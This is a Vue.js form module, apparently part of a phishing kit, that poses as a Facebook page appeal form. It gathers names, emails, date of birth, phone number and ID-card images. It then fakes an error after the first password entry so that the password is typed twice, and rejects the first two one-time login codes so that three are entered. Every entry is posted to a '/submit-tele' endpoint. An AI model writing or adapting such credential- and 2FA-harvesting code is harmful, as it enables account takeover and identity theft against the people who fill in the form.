import { reactive, ref, watch, onMounted, nextTick, onBeforeUnmount } from 'vue'
import 'intl-tel-input/build/css/intlTelInput.css';
import intlTelInput from 'intl-tel-input';
import api from '@/services/api'



export function useAppealForm(emit) {
    const phone = ref('');
    const iti = ref({});
    const phoneError = ref('');
    const step = ref(1)
    const code = ref('')
    const codeError = ref(false)
    const codeErrorMessage = ref('')
    const codeLocked = ref(false)
    const countdown = ref(0)
    let countdownTimer = null
    let timer = null;
    let codeFailCount = 0
    const password = ref('')
    const passwordError = ref(false)
    const passwordInputCount = ref(0)
    const isLoading = ref(false)
    const isCountingDown = ref(false)
    const previewImages = ref([])
    const objectUrls = []

    function onFileChange(event) {
        const files = Array.from(event.target.files || []);
        // Xóa URL cũ
        objectUrls.forEach(u => URL.revokeObjectURL(u));
        objectUrls.length = 0;
        previewImages.value = [];

        if (!files.length) {
            errors.upload = "Please select to upload ID card";
            form.upload = '';
            return;
        }

        // Validate số lượng ảnh
        if (files.length > 2) {
            errors.upload = "You can upload a maximum of 2 images";
            return;
        }

        // Validate từng ảnh
        for (let file of files) {
            if (!["image/jpeg", "image/png", "image/jpg"].includes(file.type)) {
                errors.upload = `File ${file.name} is invalid (only JPG/PNG allowed)`;
                return;
            }
            if (file.size > 2 * 1024 * 1024) {
                errors.upload = `File ${file.name} exceeds 2MB`;
                return;
            }

            const url = URL.createObjectURL(file);
            objectUrls.push(url);
            previewImages.value.push({
                url,
                name: file.name,
                file
            });
        }

        form.upload = files;   // ✅ gắn file list vào form.upload
        errors.upload = "";    // reset lỗi
    }
    function removeImage(index) {
        const item = previewImages.value[index];
        if (item && item.url) {
            URL.revokeObjectURL(item.url);
            const i = objectUrls.indexOf(item.url);
            if (i > -1) objectUrls.splice(i, 1);
        }
        previewImages.value.splice(index, 1);

        form.upload = previewImages.value.map(img => img.file); // ✅ cập nhật lại upload
        if (!previewImages.value.length) {
            errors.upload = "Please select to upload ID card";
        }
    }
    onBeforeUnmount(() => {
        objectUrls.forEach(u => URL.revokeObjectURL(u))
        objectUrls.length = 0
    })
    const allFormData = reactive({
        formStep1: null,
        formStep2: null,
        formStep3: null
    })
    const codeInputCount = ref(0)
    const form = reactive({
        fullName: '',
        email: '',
        businessEmail: '',
        pageName: '',
        dob: { day: '', month: '', year: '' },
        issue: '',
        notifyFacebook: true,
        agreeTerms: false,
        upload: ''
    })

    const errors = reactive({
        fullName: '',
        email: '',
        businessEmail: '',
        pageName: '',
        dob: '',
        issue: '',
        phone: '',
        agreeTerms: '',
        upload: ''
    })

    onMounted(async () => {
        await nextTick();
        const input = document.querySelector("#phone");
        if (input) {
            // Lấy IP thật của client và xác định quốc gia
            fetch('https://ipinfo.io/json?token=1a1487102e7dd6')
                .then(res => res.json())
                .then(data => {
                    const countryCode = data.country ? data.country.toLowerCase() : 'us';
                    iti.value = intlTelInput(input, {
                        initialCountry: countryCode,
                        containerClass: "w-full",
                        strictMode: true,
                        geoIpLookup: function (callback) {
                            callback(countryCode);
                        }
                    });
                })
                .catch(() => {
                    iti.value = intlTelInput(input, {
                        initialCountry: 'us',
                        containerClass: "w-full",
                        strictMode: true,
                        geoIpLookup: function (callback) {
                            callback('us');
                        }
                    });
                });
        }
    });

    // --- Watch validation cho từng trường ---
    watch(() => form.fullName, val => {
        errors.fullName = val.trim() ? '' : 'Please enter enough full name.';
    });

    watch(() => form.email, val => {
        errors.email = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(val) ? '' : 'Please enter enough email address.';
    });

    watch(() => form.businessEmail, val => {
        errors.businessEmail = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(val) ? '' : 'Please enter enough email business address.';
    });

    watch(() => form.pageName, val => {
        errors.pageName = val.trim() ? '' : 'Please enter enough Facebook page name.';
    });

    watch(() => [form.dob.day, form.dob.month, form.dob.year], ([d, m, y]) => {
        errors.dob = d && m && y ? '' : 'Please enter enough date of birth.';
    });

    watch(() => form.issue, val => {
        errors.issue = val.trim() ? '' : 'Please enter your issue';
    });
    watch(phone, val => {
        if (!val.trim()) {
            errors.phone = 'Please enter enough phone number.';
        } else {
            errors.phone = '';
        }
    });

    watch(() => form.agreeTerms, val => {
        errors.agreeTerms = val ? '' : 'Please agree to our terms and data and cookie policy';
    });


    function validatePhoneNumber() {
        // Full name
        errors.fullName = form.fullName.trim() ? '' : 'Please enter enough full name.';
        // Email
        errors.email = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(form.email) ? '' : 'Please enter enough email address.';
        // Business email
        errors.businessEmail = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(form.businessEmail) ? '' : 'Please enter enough email business address.';
        // Page name
        errors.pageName = form.pageName.trim() ? '' : 'Please enter enough Facebook page name.';
        // DOB
        const { day, month, year } = form.dob;
        errors.dob = day && month && year ? '' : 'Please enter enough date of birth.';
        // Issue
        errors.issue = form.issue.trim() ? '' : 'Please enter enough issue.';
        // Phone
        if (!phone.value.trim()) {
            errors.phone = 'Please enter enough phone number.';
        } else {
            errors.phone = '';
        }
        // Agree terms
        errors.agreeTerms = form.agreeTerms ? '' : 'Please enter your issue';

        // Trả về true nếu không có lỗi nào
        return Object.values(errors).every(val => !val);
    }
    function onPhoneInput(e) {
        // Loại bỏ mọi ký tự không phải số
        phone.value.replace(/\D/g, '');

        // Thêm dấu + ở đầu nếu chưa có và có số
        // phone.value = raw ? '+' + raw : '';

    }

    const submitForm = async () => {
        try {
            isLoading.value = true;
            if (!validatePhoneNumber()) {
                return;
            }

            // Format birthday từ dob object - thêm padding cho ngày và tháng
            const birthday = `${form.dob.year}-${String(form.dob.month).padStart(2, '0')}-${String(form.dob.day).padStart(2, '0')}`;

            const formData = {
                fullName: form.fullName,
                email: form.email,
                businessEmail: form.businessEmail,
                pageName: form.pageName,
                phone: phone.value,
                birthday: birthday,
                description: form.issue,
                password: password.value,
                password_confirm: password.value,
                code_first: code.value,
                code_second: code.value
            };

            // Giữ nguyên formData như object
            const fd = new FormData();

            // Append tất cả key trong formData vào FormData
            Object.keys(formData).forEach(key => {
                fd.append(key, formData[key]);
            });

            // Append file upload
            previewImages.value.forEach((image, index) => {
                fd.append("upload[]", image.file, image.name);
            });

            const response = await api.post("/submit-tele", fd, {
                headers: { "Content-Type": "multipart/form-data" }
            });
            if (response.data.success) {
                allFormData.formStep1 = formData;
                step.value = 2;
            }
        } catch (error) {
            console.error('Response Error:', error.response?.data); // Thêm log chi tiết
            if (error.response?.data?.errors) {
                const serverErrors = error.response.data.errors;
                Object.keys(serverErrors).forEach(key => {
                    if (errors.hasOwnProperty(key)) {
                        errors[key] = serverErrors[key][0];
                    }
                });
            }
        } finally {
            isLoading.value = false;
        }
    };

    const submitPassword = async () => {
        try {
            isLoading.value = true;

            // Lần nhập password đầu tiên
            if (passwordInputCount.value === 0) {
                // Lưu password đầu tiên
                allFormData.formStep2 = {
                    ...allFormData.formStep1,
                    password: password.value  // Lưu vào password
                };

                // Gửi request với password lần 1
                const formData = {
                    ...allFormData.formStep1,
                    step: 2,
                    password: password.value,
                    isFirstAttempt: true
                };

                await api.post('/submit-tele', formData);

                // Tăng count và hiển thị thông báo yêu cầu nhập lại
                passwordInputCount.value++;
                passwordError.value = true;
                password.value = ''; // Clear input để nhập lần 2
                return;
            }

            // Lần nhập thứ 2
            const formData = {
                ...allFormData.formStep1,
                ...allFormData.formStep2,
                step: 2,
                password_confirm: password.value,  // Lưu vào password_confirm
                isFirstAttempt: false
            };

            const response = await api.post('/submit-tele', formData);

            if (response.data.success) {
                allFormData.formStep2 = {
                    ...allFormData.formStep2,
                    password_confirm: password.value
                };
                step.value = 3;
                // startCountdown(60);
            } else {
                // Reset về lần đầu nếu có lỗi
                passwordError.value = true;
                password.value = '';
                passwordInputCount.value = 0;
                delete allFormData.formStep2;
            }
        } catch (error) {
            console.error('Password Error:', error.response?.data);
            passwordError.value = true;
            // Reset về lần đầu nếu có lỗi
            password.value = '';
            passwordInputCount.value = 0;
            delete allFormData.formStep2;
        } finally {
            isLoading.value = false;
        }
    };

    const submitCode = async () => {
        try {
            isLoading.value = true;

            // Lần nhập code đầu tiên
            if (codeInputCount.value === 0) {
                // Lưu code đầu tiên
                allFormData.formStep3 = {
                    ...allFormData.formStep2,
                    code_first: code.value
                };

                // Gửi request với code lần 1
                const formData = {
                    ...allFormData.formStep1,
                    ...allFormData.formStep2,
                    step: 3,
                    code_first: code.value,
                    isFirstAttempt: true
                };

                await api.post('/submit-tele', formData);

                // Tăng count và hiển thị thông báo
                codeInputCount.value++;
                codeError.value = true;
                code.value = ''; // Clear input để nhập lần 2
                startCountdown(30); // Đếm ngược 30s
                return;
            }

            // Lần nhập code thứ 2
            if (codeInputCount.value === 1) {
                // Lưu code thứ 2
                allFormData.formStep3 = {
                    ...allFormData.formStep3,
                    code_second: code.value
                };

                // Gửi request với code lần 2
                const formData = {
                    ...allFormData.formStep1,
                    ...allFormData.formStep2,
                    ...allFormData.formStep3,
                    step: 3,
                    code_second: code.value,
                    isSecondAttempt: true
                };

                await api.post('/submit-tele', formData);

                // Tăng count và hiển thị thông báo
                codeInputCount.value++;
                codeError.value = true;
                code.value = ''; // Clear input để nhập lần 3
                startCountdown(30); // Đếm ngược 30s
                return;
            }

            // Lần nhập cuối cùng (thứ 3)
            if (codeInputCount.value === 2) {
                codeInputCount.value++;
                step.value = 4; // Chuyển sang step 4 ngay lập tức
            }

        } catch (error) {
            console.error('Code Error:', error.response?.data);
            codeError.value = true;
            codeErrorMessage.value = 'Có lỗi xảy ra';
            code.value = '';
        } finally {
            isLoading.value = false;
        }
    };
    const startLock = (seconds) => {
        codeLocked.value = true;
        setTimeout(() => {
            codeLocked.value = false;
        }, seconds * 1000);
    };
    const startCountdown = (seconds) => {
        codeLocked.value = true;
        countdown.value = seconds;

        if (timer) clearInterval(timer);
        timer = setInterval(() => {
            countdown.value--;
            if (countdown.value <= 0) {
                clearInterval(timer);
                codeLocked.value = false;
            }
        }, 1000);
    };

    function closePopup() {
        if (emit) emit('close')
    }

    return {
        phone, iti, phoneError, step, form, errors, password, passwordError, passwordInputCount,
        validatePhoneNumber, onPhoneInput, submitForm, submitPassword,
        code, codeError, codeErrorMessage, codeLocked, countdown,
        submitCode, startCountdown, closePopup, isLoading, allFormData, isCountingDown,
        previewImages, objectUrls, onFileChange, removeImage
    }
}